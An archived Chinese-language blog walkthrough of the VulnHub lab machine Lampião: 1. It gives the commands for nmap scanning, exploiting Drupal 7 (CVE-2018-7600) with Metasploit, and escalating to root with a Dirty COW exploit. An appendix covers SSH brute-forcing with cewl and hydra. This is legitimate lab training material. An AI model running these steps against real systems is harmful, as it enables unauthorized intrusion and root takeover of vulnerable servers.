---
title: Lampiao打靶思路
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/12/16/Lampiao%E6%89%93%E9%9D%B6%E6%80%9D%E8%B7%AF
published_at: '2024-12-15'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: '准备靶机地址：Lampião: 1 ~ VulnHub 下载镜像，从Vm打开，给靶机设为NAT模式 开打主机发现扫描kali下的整个c段，可以用老方法，先关闭靶机扫一次，再开启扫一次，多的就是靶机 sudo nmap -sn
  192.168.200.128/24 我这里是192.168.200.135 端口扫描sudo...'
license: 版权归原作者所有
content_hash: sha256:273c35380d73da55b41d9941b570dd8a394c1211ae4343987adf746b4fd86d29
---

> **原文标题**：Lampiao打靶思路
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/12/16/Lampiao%E6%89%93%E9%9D%B6%E6%80%9D%E8%B7%AF>
> **发布日期**：2024-12-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 准备

靶机地址：[Lampião: 1 ~ VulnHub](https://www.vulnhub.com/entry/lampiao-1,249/)

下载镜像，从Vm打开，给靶机设为NAT模式

### 开打

#### 主机发现

扫描kali下的整个c段，可以用老方法，先关闭靶机扫一次，再开启扫一次，多的就是靶机

`sudo nmap -sn 192.168.200.128/24`

![](./images/01.webp)

我这里是`192.168.200.135`

#### 端口扫描

`sudo nmap -min-rate 10000 192.168.200.134`

![](./images/02.webp)

可以发现开放了22端口和80端口

我们访问80端口，发现80端口没东西

![](./images/03.webp)

可能还有没扫到的端口

做一个全端口扫描

`nmap -p- 192.168.200.135`

![](./images/04.webp)

确实有一个1898端口

看看详细信息

`sudo nmap -sT -sV -sC -O -p1898 192.168.200.135`

![](./images/05.webp)

可以发现是开放http服务，并且使用的CMS为Drupal，版本为7

#### getshell

通过搜索可知Drupal 7存在CVE-2018-7600

我们看看MSF有没有历史漏洞

`search Drupal`

![](./images/06.webp)

第二条是2018年的

`use 1`

`show options`

![](./images/07.webp)

`set rhosts 192.168.200.135`

`set rport 1898`

targeturi选择(**后面发现不填也是可以的**)，在一般的Drupal CVE-2018-7600中使用的是`/user/register`

而我们这里要使用`/?q=user/register`，在主页面点击Create new account即可发现

![](./images/08.webp)

`set targeturi /?q=user/register`

![](./images/09.webp)

`run`

![](./images/10.webp)

#### 提权

上传探针到/tmp目录

![](./images/11.webp)

`shell`

`cd /tmp`进入/tmp目录

`ls -l` 查看文件权限

`chmod +x 1.sh` 给权限

`./1.sh` 运行脚本

![](./images/12.webp)

发现存在脏牛提权

![](./images/13.webp)

下载exp：<https://github.com/gbonacini/CVE-2016-5195>

先退出shell

上传cow.cpp

`upload cow.cpp /tmp/cow.cpp`

![](./images/14.webp)

`g++ -Wall -pedantic -o2 -std=c++11 -pthread -o dcow cow.cpp -lutil`编译exp
`./dcow`执行exp

![](./images/15.webp)

root密码被改为`dirtyCowFun`了

直接使用ssh登录

`ssh root@192.168.200.135`

`cat flag.txt`

![](./images/16.webp)

结束

#### 总结

Lampiao是一个简单靶场，主要内容就是对CVE-2018-7600的使用和脏牛提权

##### 其他：

1898端口页面还存在一个普通用户的用户名和密码，在`/?q=node/2`下可以发现m4a文件里有用户名tiago

![](./images/17.webp)

利用cewl生成密码字典

`cewl http://192.168.200.135:1898/ -w Lampiao.txt`

hydra爆破ssh

`hydra -l tiago -P Lampiao.txt 192.168.200.135 ssh`

![](./images/18.webp)

爆破出密码`Virgulino`

`ssh tiago@192.168.200.135`

成功登入tiago

![](./images/19.webp)
